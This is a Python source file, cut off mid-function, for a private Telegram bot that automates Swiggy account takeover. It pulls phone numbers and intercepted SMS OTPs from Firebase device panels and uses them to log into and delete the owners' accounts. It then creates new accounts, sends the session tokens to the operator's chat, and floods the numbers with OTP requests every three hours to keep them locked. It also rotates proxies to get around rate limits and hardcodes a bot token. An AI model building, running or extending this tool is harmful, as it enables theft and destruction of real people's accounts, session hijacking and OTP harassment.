#!/usr/bin/env python3
"""Swiggy Auto Bot v5 — Private DM Only Telegram UI + batch runner + TXT converter + Auto-Lock & Scheduler."""
from __future__ import annotations
import asyncio, io, json, logging, os, re, sys, time, warnings, zipfile
from datetime import datetime, timedelta
from typing import Any, Dict, List, Optional

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from telegram import (Update, ReplyKeyboardMarkup, KeyboardButton,
                      InlineKeyboardButton, InlineKeyboardMarkup, BotCommand)
from telegram.error import BadRequest
from telegram.ext import (Application, CommandHandler, MessageHandler,
                          CallbackQueryHandler, ContextTypes, filters)

from core.helpers import (
    ADMIN_IDS, SIGNUP_NAME, SEND_CONCURRENCY, SMS_WAIT_TIMEOUT, PROGRESS_EDIT_EVERY,
    PROXY_LIST, FIREBASE_CONF_FILE, ADMIN_CHAT_FILE, USERS_FILE,
    DONE_PHONES, STALE_NUMBERS, active_sessions, _proxy_ctx,
    load_done_phones, store_session_txt, ready_json_files, take_json_files, wipe_store,
    _clean_phone, _short, _normalize_fb_url, canonical_session, session_json_text, _sticky_proxy,
    _collect_panels_from_text, fetch_clients, fetch_phone_from_messages, fetch_otp_from_firebase,
    request_otp, verify_otp, request_delete_otp, confirm_delete, signup_account, _ensure_token,
    load_stale, mark_stale,
    load_proxies_into_memory, proxy_add, proxy_remove, proxy_clear, proxy_list, mask_proxy,
)

warnings.filterwarnings("ignore", category=RuntimeWarning)

BOT_TOKEN = os.getenv("BOT_TOKEN", "8880114377:AAH9mnEdvpw7m2lXhyz6MO15773X1f9d4Wo").strip()
if not BOT_TOKEN:
    raise SystemExit("Set BOT_TOKEN")

logging.basicConfig(format="%(asctime)s  %(levelname)-8s  %(message)s", datefmt="%H:%M:%S", level=logging.INFO)
for noisy in ("httpx", "telegram", "aiohttp", "telegram.ext"):
    logging.getLogger(noisy).setLevel(logging.WARNING)
log = logging.getLogger("swiggy.bot")

MAX_MSG = 3800
LOCK_INTERVAL_SEC = 3 * 3600  # 3 hours

_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
ADMINS_FILE = os.path.join(_BASE_DIR, "admins.json")
LOCKED_FILE = os.path.join(_BASE_DIR, "locked_phones.json")
LIMIT_HITS_FILE = os.path.join(_BASE_DIR, "limit_hits.json")
LIMIT_ERROR_MARKERS = (
    "too many otp requests",
    "reached the daily limit for otp",
    "daily limit for otp requests",
    "please try again after a few hours",
)

batch_running = False
batch_stop_requested = False
batch_task: Optional[asyncio.Task] = None
batch_snapshot: Dict[str, Any] = {}
bot_users: Dict[int, Dict] = {}
_user_locks: Dict[int, asyncio.Lock] = {}
_locks_guard = asyncio.Lock()

# Auto-lock, Limit-Hits & Scheduler state
locked_phones: List[str] = []
limit_hits: Dict[str, Dict[str, Any]] = {}
automation_enabled = True
lock_loop_task: Optional[asyncio.Task] = None
schedule_task: Optional[asyncio.Task] = None
schedule_target_dt: Optional[datetime] = None

# ─── PERSISTENCE FOR ADMINS / LOCKED / LIMIT HITS ───
def load_admins() -> None:
    if os.path.isfile(ADMINS_FILE):
        try:
            with open(ADMINS_FILE) as f:
                raw = json.load(f) or []
            for x in raw:
                if str(x).isdigit():
                    ADMIN_IDS.add(int(x))
        except Exception as e:
            log.warning(f"load admins: {e}")

def save_admins() -> None:
    try:
        with open(ADMINS_FILE, "w") as f:
            json.dump(sorted(ADMIN_IDS), f, indent=2)
    except Exception as e:
        log.warning(f"save admins: {e}")

def load_locked_phones() -> None:
    global locked_phones
    if os.path.isfile(LOCKED_FILE):
        try:
            with open(LOCKED_FILE) as f:
                raw = json.load(f) or []
            locked_phones = list(dict.fromkeys(str(x) for x in raw if x))
        except Exception:
            locked_phones = []

def save_locked_phones() -> None:
    try:
        with open(LOCKED_FILE, "w") as f:
            json.dump(list(dict.fromkeys(locked_phones)), f, indent=2)
    except Exception as e:
        log.warning(f"save locked: {e}")

def load_limit_hits() -> None:
    global limit_hits
    if os.path.isfile(LIMIT_HITS_FILE):
        try:
            with open(LIMIT_HITS_FILE) as f:
                limit_hits = json.load(f) or {}
        except Exception:
            limit_hits = {}

def save_limit_hits() -> None:
    try:
        with open(LIMIT_HITS_FILE, "w") as f:
            json.dump(limit_hits, f, indent=2)
    except Exception as e:
        log.warning(f"save limit hits: {e}")

def is_limit_error(msg: str) -> bool:
    low = (msg or "").lower()
    return any(m in low for m in LIMIT_ERROR_MARKERS)

def record_limit_hit(phone: str, fb_url: str, client_id: str, reason: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if not ph:
        return
    limit_hits[ph] = {
        "fb_url": fb_url,
        "client_id": client_id,
        "reason": str(reason)[:160],
        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    }
    save_limit_hits()

def clear_limit_hit(phone: str) -> None:
    ph = _clean_phone(phone) or str(phone)
    if ph in limit_hits:
        limit_hits.pop(ph, None)
        save_limit_hits()

async def _safe_edit(query, text: str, parse_mode: str = "Markdown", reply_markup=None):
    try:
        await query.edit_message_text(text, parse_mode=parse_mode, reply_markup=reply_markup)
    except BadRequest as e:
        if "not modified" not in str(e).lower():
            log.warning(f"edit error: {e}")
    except Exception as e:
        log.warning(f"edit err: {e}")

async def get_user_lock(chat_id: int) -> asyncio.Lock:
    async with _locks_guard:
        if chat_id not in _user_locks:
            _user_locks[chat_id] = asyncio.Lock()
        return _user_locks[chat_id]

# ─── AUTO-LOCK OTP TRIGGER ───
async def trigger_otp_lock_once(phone: str, max_hits: int = 3) -> Dict[str, Any]:
    """Triggers login OTP up to `max_hits` times (or until Swiggy returns an error/limit)."""
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    sent = 0
    last_msg = ""
    for i in range(max_hits):
        try:
            res = await request_otp(phone)
        except Exception as exc:
            last_msg = str(exc)[:80]
            break
        if res.get("ok"):
            sent += 1
            log.info(f"[LOCK] {phone} hit {i+1}/{max_hits} OK")
            await asyncio.sleep(1.5)
        else:
            last_msg = str(res.get("msg") or "error")
            log.info(f"[LOCK] {phone} hit {i+1}/{max_hits} stopped: {last_msg}")
            break
    return {"phone": phone, "sent": sent, "last_msg": last_msg}

async def run_auto_lock_cycle(bot, chat_id: int, phones: List[str], hits_per_phone: int = 10, label: str = "3h Auto-Lock"):
    """Runs OTP trigger on every phone until Swiggy returns limit/error."""
    if not phones:
        return
    lines = [f"🔒 *{label}* started for *{len(phones)}* number(s)..."]
    await _send_long_bot(bot, chat_id, "\n".join(lines))
    report = [f"🔒 *{label} Report*"]
    for ph in phones:
        r = await trigger_otp_lock_once(ph, max_hits=hits_per_phone)
        status = f"sent {r['sent']}x"
        if r["last_msg"]:
            status += f" (stopped: `{r['last_msg'][:40]}`)"
        report.append(f"• `{ph}` — {status}")
    await _send_long_bot(bot, chat_id, "\n".join(report))

async def retry_limit_hit_numbers(bot, chat_id: int):
    """Every 3h, retry Swiggy limit-hit numbers. If limit clears, run Delete -> Signup -> JSON and lock."""
    if not limit_hits:
        return
    snapshot = list(limit_hits.items())
    await _send_long_bot(bot, chat_id, f"⏳ *Retrying {len(snapshot)} Limit-Hit number(s)...*")
    for phone, info in snapshot:
        fb_url = info.get("fb_url", "")
        cid = info.get("client_id", "")
        if not fb_url or not cid:
            continue
        res = await check_and_delete_one(fb_url, cid, phone, 0)
        if res.get("status") == "success":
            sr = await signup_one(fb_url, cid, phone, 0, res.get("deleted", False))
            if sr.get("status") in ("success", "partial"):
                sess = sr.get("session") or {}
                if sess:
                    canon = canonical_session(sess)
                    if not canon["mobile"]:
                        canon["mobile"] = phone
                    active_sessions[canon["mobile"]] = canon
                    try:
                        await _push_json(bot, chat_id, canon["mobile"], session_json_text(canon))
                    except Exception:
                        pass
                    clear_limit_hit(phone)
                    if canon["mobile"] not in locked_phones:
                        locked_phones.append(canon["mobile"])
                        save_locked_phones()
                    await run_auto_lock_cycle(bot, chat_id, [canon["mobile"]], hits_per_phone=3, label="Recovered JSON 3x Lock")
        else:
            reason = str(res.get("reason") or "")
            if is_limit_error(reason):
                record_limit_hit(phone, fb_url, cid, reason)

async def auto_lock_loop_runner(app: Application, chat_id: int):
    """Background loop that triggers OTP lock every 3 hours on all collected JSON numbers + retries limit hits."""
    try:
        while True:
            await asyncio.sleep(LOCK_INTERVAL_SEC)
            if not automation_enabled:
                continue
            if locked_phones:
                await run_auto_lock_cycle(
                    app.bot,
                    chat_id,
                    list(dict.fromkeys(locked_phones)),
                    hits_per_phone=10,
                    label="3h Auto-Lock Cycle",
                )
            if limit_hits:
                await retry_limit_hit_numbers(app.bot, chat_id)
    except asyncio.CancelledError:
        log.info("auto-lock loop cancelled")
        raise

def ensure_auto_lock_loop(app: Application, chat_id: int):
    global lock_loop_task
    if automation_enabled and (lock_loop_task is None or lock_loop_task.done()):
        lock_loop_task = asyncio.create_task(auto_lock_loop_runner(app, chat_id))

# ─── SCHEDULED RUNNER ───
def _parse_schedule_time(day_choice: str, raw_time: str) -> Optional[datetime]:
    raw_time = raw_time.strip().upper()
    now = datetime.now()
    parsed_t = None
    for fmt in ("%H:%M", "%I:%M %p", "%I:%M%p", "%I %p", "%I%p"):
        try:
            parsed_t = datetime.strptime(raw_time, fmt).time()
            break
        except ValueError:
            continue
    if parsed_t is None:
        return None
    target_date = now.date() if day_choice == "today" else (now.date() + timedelta(days=1))
    return datetime.combine(target_date, parsed_t)

async def scheduled_job_runner(app: Application, chat_id: int, target_dt: datetime):
    global batch_running, batch_stop_requested, batch_task, schedule_target_dt
    try:
        run_at = target_dt - timedelta(hours=3)
        wait_sec = (run_at - datetime.now()).total_seconds()
        if wait_sec > 0:
            await _send_long_bot(
                app.bot,
                chat_id,
                f"⏰ *Schedule set!*\n"
                f"Target time: `{target_dt.strftime('%Y-%m-%d %H:%M')}`\n"
                f"Batch start (3h before): `{run_at.strftime('%Y-%m-%d %H:%M')}`\n"
                f"Waiting *{int(wait_sec // 60)} min*...",
            )
            await asyncio.sleep(wait_sec)
        else:
            await _send_long_bot(
                app.bot,
                chat_id,
                f"⏰ 3h window already started for `{target_dt.strftime('%Y-%m-%d %H:%M')}` — starting batch now!",
            )

        # Keep retrying batch until at least 1 JSON is created (or user cancels)
        attempt = 0
        while automation_enabled:
            attempt += 1
            if batch_running:
                await asyncio.sleep(5)
                continue
            batch_running = True
            batch_stop_requested = False
            before_count = len(ready_json_files())
            await _send_long_bot(app.bot, chat_id, f"⏰ *Scheduled Batch Attempt #{attempt}* starting (Delete → Re-Login → JSON)...")
            await run_batch(app, chat_id)
            after_count = len(ready_json_files())
            if after_count > before_count or locked_phones:
                break
            await _send_long_bot(app.bot, chat_id, "⚠️ No JSON created yet — retrying in 30 seconds until JSON is made...")
            await asyncio.sleep(30)

        schedule_target_dt = None
        ensure_auto_lock_loop(app, chat_id)
        await _send_long_bot(app.bot, chat_id, "✅ *Scheduled JSON done!* 3-hour auto-lock loop is active.")
    except asyncio.CancelledError:
        schedule_target_dt = None
        log.info("scheduled job cancelled")
        raise

# ─── FIREBASE URLS ───
def load_firebase_urls() -> List[str]:
    if not os.path.isfile(FIREBASE_CONF_FILE): return []
    try:
        with open(FIREBASE_CONF_FILE) as f:
            data = json.load(f)
        urls = data.get("urls") or ([] if not data.get("url") else [data["url"]])
        out = []
        for u in urls:
            if not u: continue
            try: out.append(_normalize_fb_url(str(u)))
            except Exception:
                s = str(u).strip().rstrip("/")
                if s.endswith(".firebaseio"): s += ".com"
                out.append(s)
        seen, clean = set(), []
        for u in out:
            if u not in seen: seen.add(u); clean.append(u)
        return clean
    except Exception:
        return []

def save_firebase_urls(urls: List[str]) -> None:
    with open(FIREBASE_CONF_FILE, "w") as f:
        json.dump({"urls": [u.strip().rstrip("/") for u in urls]}, f, indent=2)

def add_firebase_url(url: str) -> List[str]:
    urls = load_firebase_urls()
    try: url = _normalize_fb_url(url)
    except Exception:
        url = url.strip().rstrip("/")
        if url.endswith(".firebaseio"): url += ".com"
    if url and url not in urls:
        urls.append(url); save_firebase_urls(urls)
    return urls

def clear_firebase_urls() -> None:
    save_firebase_urls([])

# ─── BOT USERS (PRIVATE DM ACCESS ONLY) ───
def load_bot_users() -> None:
    global bot_users
    if not os.path.isfile(USERS_FILE): bot_users = {}; return
    try:
        with open(USERS_FILE) as f:
            raw = json.load(f)
        bot_users = {int(k): v for k, v in (raw or {}).items()}
    except Exception:
        bot_users = {}

def save_bot_users() -> None:
    try:
        with open(USERS_FILE, "w") as f:
            json.dump({str(k): v for k, v in bot_users.items()}, f, indent=2)
    except Exception as e:
        log.warning(f"save users: {e}")

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def is_approved(uid: int) -> bool:
    return is_admin(uid)

def register_user(user) -> Dict:
    uid = int(user.id)
    rec = bot_users.get(uid) or {}
    rec.update({"name": (user.full_name or user.first_name or "Admin")[:80],
                "username": (user.username or "")[:64],
                "joined_at": rec.get("joined_at") or time.time(),
                "approved": True,
                "banned": False})
    bot_users[uid] = rec
    save_bot_users()
    return rec

def save_admin_chat(chat_id: int) -> None:
    with open(ADMIN_CHAT_FILE, "w") as f:
        f.write(str(chat_id))

# ─── SEND HELPERS ───
async def _send_long_bot(bot, chat_id: int, text: str, parse_mode: str = "Markdown", reply_markup=None):
    kwargs = dict(parse_mode=parse_mode)
    if reply_markup is not None: kwargs["reply_markup"] = reply_markup
    if len(text) <= MAX_MSG:
        try: await bot.send_message(chat_id=chat_id, text=text, **kwargs)
        except Exception as e: log.warning(f"send: {e}")
        return
    buf, first = "", True
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            try:
                await bot.send_message(chat_id=chat_id, text=buf,
                    **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
            except Exception as e: log.warning(f"send: {e}")
            first = False; buf = line
        else: buf = f"{buf}\n{line}" if buf else line
    if buf:
        try:
            await bot.send_message(chat_id=chat_id, text=buf,
                **(dict(parse_mode=parse_mode, reply_markup=reply_markup) if first and reply_markup is not None else dict(parse_mode=parse_mode)))
        except Exception as e: log.warning(f"send: {e}")

async def _send_long_msg(message, text: str, reply_markup=None):
    if len(text) <= MAX_MSG:
        await message.reply_text(text, parse_mode="Markdown", reply_markup=reply_markup); return
    buf = ""
    for line in text.split("\n"):
        if len(buf) + len(line) + 1 > MAX_MSG:
            await message.reply_text(buf, parse_mode="Markdown"); buf = line
        else: buf = (buf + "\n" + line) if buf else line
    if buf: await message.reply_text(buf, parse_mode="Markdown", reply_markup=reply_markup)

# ─── PROGRESS DASHBOARD ───
class Progress:
    def __init__(self, bot, chat_id: int):
        self.bot = bot; self.chat_id = chat_id
        self.message_id: Optional[int] = None
        self.last = 0.0; self.lock = asyncio.Lock()

    async def start(self, text: str):
        try:
            m = await self.bot.send_message(chat_id=self.chat_id, text=text)
            self.message_id = m.message_id
        except Exception as e: log.warning(f"progress start: {e}")

    async def update(self, text: str, force: bool = False):
        if not self.message_id: return
        if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
        async with self.lock:
            if not force and time.monotonic() - self.last < PROGRESS_EDIT_EVERY: return
            try:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text)
                self.last = time.monotonic()
            except Exception: pass

    async def finish(self, text: str):
        if not self.message_id:
            await _send_long_bot(self.bot, self.chat_id, text); return
        try:
            if len(text) <= MAX_MSG:
                await self.bot.edit_message_text(chat_id=self.chat_id, message_id=self.message_id, text=text, parse_mode="Markdown")
            else: await _send_long_bot(self.bot, self.chat_id, text)
        except Exception: await _send_long_bot(self.bot, self.chat_id, text)

# ─── CHECK → DELETE ───
async def check_and_delete_one(fb_url: str, client_id: str, phone: str, panel_idx: int) -> Dict:
    prefix = f"[P{panel_idx}] {phone}"
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "deleted": False, "session": None}
    if phone in STALE_NUMBERS:
        result["reason"] = "stale_blacklist"; log.info(f"{prefix} stale blacklist — skip"); return result
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = sdata.get("msg", "?"); result["reason"] = f"send_fail: {err}"
        if is_limit_error(err):
            record_limit_hit(phone, fb_url, client_id, result["reason"])
        log.info(f"{prefix} send fail: {err}"); return result
    log.info(f"{prefix} login OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        err = v.get("msg", "verify_fail")
        if err in ("no_token", "stale_session"):
            result["reason"] = "stale_or_deleted"; mark_stale(phone)
            log.info(f"{prefix} stale/deleted — blacklist")
        else:
            result["reason"] = f"verify_fail: {err}"; log.info(f"{prefix} verify fail: {err}")
        return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} logged in uid={session.get('customerId') or session.get('userid')}")
    result["session"] = session
    d = await request_delete_otp(session)
    if not d.get("ok"):
        sc = d.get("statusCode")
        if sc == 999:
            result["reason"] = "stale_session"; mark_stale(phone); log.info(f"{prefix} session expired — blacklist")
        elif sc == 24:
            result["reason"] = "not_registered"; result["status"] = "success"; log.info(f"{prefix} not registered")
        else:
            result["reason"] = f"user_check_fail: sc={sc}"; log.info(f"{prefix} user_check fail: sc={sc}")
        return result
    log.info(f"{prefix} archive OTP triggered, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
    if not del_otp:
        result["reason"] = "no_delete_otp"; log.info(f"{prefix} no delete OTP"); return result
    log.info(f"{prefix} delete OTP: {del_otp}")
    d2 = await confirm_delete(session, del_otp)
    if not d2.get("ok"):
        sc = d2.get("statusCode")
        if sc == 999: result["reason"] = "stale_session"; mark_stale(phone)
        else: result["reason"] = f"delete_fail: sc={sc}"
        log.info(f"{prefix} delete fail: sc={sc}"); return result
    result["deleted"] = True; result["status"] = "success"
    log.info(f"{prefix} DELETED (archived)")
    return result

# ─── SIGNUP ───
async def signup_one(fb_url: str, client_id: str, phone: str, panel_idx: int, was_deleted: bool = False) -> Dict:
    prefix = f"[S{panel_idx}] {phone}"
    _proxy_ctx.set(_sticky_proxy(phone) or "")
    result = {"mobile": phone, "status": "fail", "reason": "", "session": None}
    try: sdata = await request_otp(phone)
    except Exception as exc: sdata = {"ok": False, "msg": str(exc)[:80]}
    if not sdata.get("ok"):
        err = sdata.get("msg", "?")
        result["reason"] = f"send_fail: {err}"
        if is_limit_error(err):
            record_limit_hit(phone, fb_url, client_id, result["reason"])
        log.info(f"{prefix} send fail"); return result
    log.info(f"{prefix} signup OTP sent, waiting Firebase...")
    trigger_ms = int(time.time() * 1000)
    otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, set())
    if not otp:
        result["reason"] = "no_otp"; log.info(f"{prefix} no OTP"); return result
    log.info(f"{prefix} OTP: {otp}")
    v = await verify_otp(sdata, otp, name=SIGNUP_NAME)
    if not v.get("ok") or not (v.get("session") or {}).get("token"):
        result["reason"] = f"verify_fail: {v.get('msg')}"; log.info(f"{prefix} verify fail"); return result
    session = v["session"]; session["_fb"] = fb_url
    log.info(f"{prefix} verified uid={session.get('customerId')}")
    log.info(f"{prefix} signup name='{SIGNUP_NAME}'")
    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok") and s.get("msg") == "ALREADY_EXIST":
        log.info(f"{prefix} 'already exist' → force delete retry")
        d = await request_delete_otp(session)
        if d.get("ok"):
            trigger_ms = int(time.time() * 1000)
            del_otp = await fetch_otp_from_firebase(fb_url, client_id, trigger_ms, SMS_WAIT_TIMEOUT, {otp})
            if del_otp:
                d2 = await confirm_delete(session, del_otp)
                if d2.get("ok"):
                    log.info(f"{prefix} force delete OK — retry signup")
                    s = await signup_account(phone, SIGNUP_NAME, session)
    if not s.get("ok"):
        result["reason"] = str(s.get("msg"))[:120]
        log.info(f"{prefix} signup fail: {result['reason']}")
        if session.get("token"):
            _ensure_token(session); result["status"] = "partial"; result["session"] = session
        return result
    _ensure_token(session)
    log.info(f"{prefix} signup OK → uid={session.get('customerId')}")
    result["status"] = "success"; result["session"] = session
    return result

async def _push_json(bot, chat_id: int, phone: str, txt: str) -> str:
    path = store_session_txt(phone, txt)
    bio = io.BytesIO((phone + "\n" + txt.strip() + "\n").encode("utf-8"))
    bio.name = f"{phone}.txt"
    try:
        await bot.send_document(chat_id=chat_id, document=bio, filename=f"{phone}.txt", caption=f"✅ {phone}")
    except Exception as e:
        log.warning(f"send json {phone}: {e}")
    return path

# ─── PANEL DRIVER ───
async def process_panel(fb_url: str, panel_idx: int, total_panels: int, bot, chat_id: int) -> Dict[str, int]:
    counts = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    clients = await fetch_clients(fb_url)
    if not clients:
        log.info(f"[panel {panel_idx}] no online devices"); return counts
    devs: List[Dict] = []
    for c in clients:
        phone = c.get("phone")
        if not phone or phone == "-": phone = await fetch_phone_from_messages(fb_url, c["id"])
        clean = _clean_phone(phone) if phone else None
        if clean: devs.append({"client_id": c["id"], "phone": clean, "fb_url": fb_url})
    if not devs:
        log.info(f"[panel {panel_idx}] no valid phones"); return counts
    sem = asyncio.Semaphore(max(1, SEND_CONCURRENCY))
    async def _check(dev):
        async with sem:
            try: return await check_and_delete_one(dev["fb_url"], dev["client_id"], dev["phone"], panel_idx)
            except Exception as exc:
                return {"mobile": dev["phone"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "deleted": False, "session": None}
    check_results = await asyncio.gather(*(_check(d) for d in devs))
    survivors = []
    for r in check_results:
        counts["checked"] += 1
        if r.get("reason") == "stale_blacklist": counts["stale"] += 1
        if r.get("status") == "success":
            if r.get("deleted"): counts["deleted"] += 1
            survivors.append(r)
        else: counts["failed"] += 1
    await _send_long_bot(bot, chat_id,
        f"📊 Panel {panel_idx}/{total_panels} check done\n"
        f"   checked: {counts['checked']} | deleted: {counts['deleted']} | fail: {counts['failed']}")
    if not survivors: return counts
    async def _signup(r):
        async with sem:
            try:
                cid = next((d["client_id"] for d in devs if d["phone"] == r["mobile"]), None)
                return await signup_one(fb_url, cid, r["mobile"], panel_idx, r.get("deleted", False))
            except Exception as exc:
                return {"mobile": r["mobile"], "status": "fail", "reason": f"exc:{str(exc)[:60]}", "session": None}
    signup_results = await asyncio.gather(*(_signup(r) for r in survivors))
    newly_created: List[str] = []
    for sr in signup_results:
        if sr.get("status") in ("success", "partial"):
            counts["signed_up"] += 1
            sess = sr.get("session") or {}
            if sess:
                canon = canonical_session(sess)
                if not canon["mobile"]: canon["mobile"] = sr.get("mobile", "")
                active_sessions[canon["mobile"]] = canon
                txt = session_json_text(canon)
                try: await _push_json(bot, chat_id, canon["mobile"], txt)
                except Exception: pass
                if canon["mobile"]:
                    clear_limit_hit(canon["mobile"])
                    newly_created.append(canon["mobile"])
                    if canon["mobile"] not in locked_phones:
                        locked_phones.append(canon["mobile"])
                        save_locked_phones()
        else: counts["failed"] += 1

    # Immediately send 3 extra login OTPs on every newly created JSON number
    if newly_created:
        await run_auto_lock_cycle(
            bot,
            chat_id,
            list(dict.fromkeys(newly_created)),
            hits_per_phone=3,
            label="Post-JSON 3x OTP Lock",
        )
    return counts

# ─── BATCH RUNNER ───
async def run_batch(app: Application, chat_id: int):
    global batch_running, batch_stop_requested, batch_snapshot
    if not chat_id:
        batch_running = False; return
    batch_stop_requested = False
    load_done_phones(); load_stale()
    batch_snapshot = {"checked": 0, "deleted": 0, "signed_up": 0, "failed": 0, "stale": 0}
    progress: Optional[Progress] = None
    async def say(text: str, reply_markup=None):
        await _send_long_bot(app.bot, chat_id, text, reply_markup=reply_markup)
    try:
        fb_urls = load_firebase_urls()
        if not fb_urls:
            await say("❌ No Firebase set. Tap ➕ Add Firebase.", reply_markup=main_keyboard(chat_id)); return
        progress = Progress(app.bot, chat_id)
        await progress.start("🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n🔄 Starting…")
        for i, fb_url in enumerate(fb_urls, 1):
            if batch_stop_requested: break
            await progress.update(
                f"🔥 *FIREBASE LIVE*\n━━━━━━━━━━━━━━━━\n"
                f"📱 Panel {i}/{len(fb_urls)}\n"
                f"   checked: {batch_snapshot['checked']}\n"
                f"   deleted: {batch_snapshot['deleted']}\n"
                f"   signed_up: {batch_snapshot['signed_up']}\n"
                f"   failed: {batch_snapshot['failed']}\n"
                f"   stale: {batch_snapshot['stale']}", force=True)
            try: c = await process_panel(fb_url, i, len(fb_urls), app.bot, chat_id)
            except Exception as exc:
                log.exception(f"panel {i} crashed: {exc}"); c = {}
            for k in batch_snapshot: batch_snapshot[k] += int(c.get(k, 0) or 0)
        report = (
            ("🛑 *Batch stopped*" if batch_stop_requested else "🏁 *Batch complete*") + "\n\n"
            f"Checked  : {batch_snapshot['checked']}\n"
            f"Deleted  : {batch_snapshot['deleted']}\n"
            f"Signed up: {batch_snapshot['signed_up']}\n"
            f"Failed   : {batch_snapshot['failed']}\n"
            f"Stale    : {batch_snapshot['stale']}\n"
            f"Limit Hits Saved: {len(limit_hits)}")
        if progress: await progress.finish(report)
        else: await say(report, reply_markup=main_keyboard(chat_id))
        if locked_phones or limit_hits:
            ensure_auto_lock_loop(app, chat_id)
    except asyncio.CancelledError:
        try:
            if progress: await progress.finish("🛑 Batch cancelled.")
        except Exception: pass
        raise
    except Exception as e:
        log.exception("batch error")
        try: await say(f"❌ Batch error: {e}", reply_markup=main_keyboard(chat_id))
        except Exception: pass
    finally:
        batch_running = False; batch_stop_requested = False; batch_snapshot.clear()
        log.info("batch done")

# ─── UI ───
def main_keyboard(uid: int = 0) -> ReplyKeyboardMarkup:
    rows = [
        [KeyboardButton("🚀 Run Batch"), KeyboardButton("⏰ Schedule")],
        [KeyboardButton("📊 Status"), KeyboardButton("✍️ Manual")],
        [KeyboardButton("📄 Convert to TXT"), KeyboardButton("➕ Add Firebase")],
        [KeyboardButton("📋 List Firebase"), KeyboardButton("➖ Remove Firebase")],
        [KeyboardButton("🌐 Proxies"), KeyboardButton("📤 Withdraw")],
        [KeyboardButton("🚪 Reset")],
    ]
    if uid and is_admin(uid): rows.append([KeyboardButton("🛠 Admin Panel")])
    return ReplyKeyboardMarkup(rows, resize_keyboard=True)

def running_keyboard() -> ReplyKeyboardMarkup:
    return ReplyKeyboardMarkup([[KeyboardButton("🛑 Stop Batch")], [KeyboardButton("📊 Status")]], resize_keyboard=True)

def schedule_keyboard() -> InlineKeyboardMarkup:
    toggle_label = "🟢 Automation: ON" if automation_enabled else "🔴 Automation: OFF"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📅 Today", callback_data="sch:today"),
         InlineKeyboardButton("📅 Tomorrow", callback_data="sch:tomorrow")],
        [InlineKeyboardButton(toggle_label, callback_data="sch:toggle")],
        [InlineKeyboardButton(f"⏳ Limit Hits ({len(limit_hits)})", callback_data="sch:limits")],
    ])

def admin_keyboard() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📢 Broadcast", callback_data="adm:broadcast"),
         InlineKeyboardButton("➕ Add Admin", callback_data="adm:add_admin")],
        [InlineKeyboardButton(f"⏳ Limit Hits ({len(limit_hits)})", callback_data="sch:limits")],
        [InlineKeyboardButton("🔥 Clear ALL Firebase", callback_data="adm:clear_fb")],
        [InlineKeyboardButton("◀️ Close", callback_data="adm:close")],
    ])

# ─── HANDLERS (PRIVATE DM ONLY) ───
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    user = update.effective_user
    chat_id = update.effective_chat.id
    if not is_approved(user.id):
        await update.message.reply_text("🚫 *Access Denied.*\nThis is a private bot.", parse_mode="Markdown")
        return

    context.user_data.clear()
    save_admin_chat(chat_id)
    register_user(user)
    urls = load_firebase_urls()
    fb_line = "\n".join(f"• `{_short(u)}`" for u in urls) if urls else "• _none_"
    await update.message.reply_text(
        f"🌙 *Swiggy Auto Bot v5 (Firebase Delete → Signup)*\n\n"
        f"*Firebases:* {len(urls)}\n{fb_line}\n"
        f"*Proxies:* {len(PROXY_LIST)}\n"
        f"*Signup name:* `{SIGNUP_NAME}`\n"
        f"*Limit Hits saved:* `{len(limit_hits)}`\n\n"
        f"*Firebase AUTO*\nAdd FB → Run Batch → login → delete → signup → JSON → 3x OTP Lock (every 3h)\n\n"
        f"*Schedule*\nSet Today/Tomorrow time → auto-runs 3h before → loops every 3h\n\n"
        f"*Manual*\nNumber → OTP → Instant JSON file",
        parse_mode="Markdown", reply_markup=main_keyboard(user.id))

async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    uid = update.effective_user.id if update.effective_user else 0
    if not is_admin(uid):
        await update.message.reply_text("🚫 *Access Denied.* Admin only.", parse_mode="Markdown")
        return
    await update.message.reply_text(
        f"🛠 *Admin Panel*\n"
        f"Admin ID: `{', '.join(str(a) for a in sorted(ADMIN_IDS))}`\n"
        f"Users: *{len(bot_users)}* · Locked: *{len(locked_phones)}* · Limit Hits: *{len(limit_hits)}*\n"
        f"Automation: *{'ON' if automation_enabled else 'OFF'}*\n"
        f"Mode: *Private DM Only*",
        parse_mode="Markdown", reply_markup=admin_keyboard())

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global batch_running, batch_task, batch_stop_requested
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
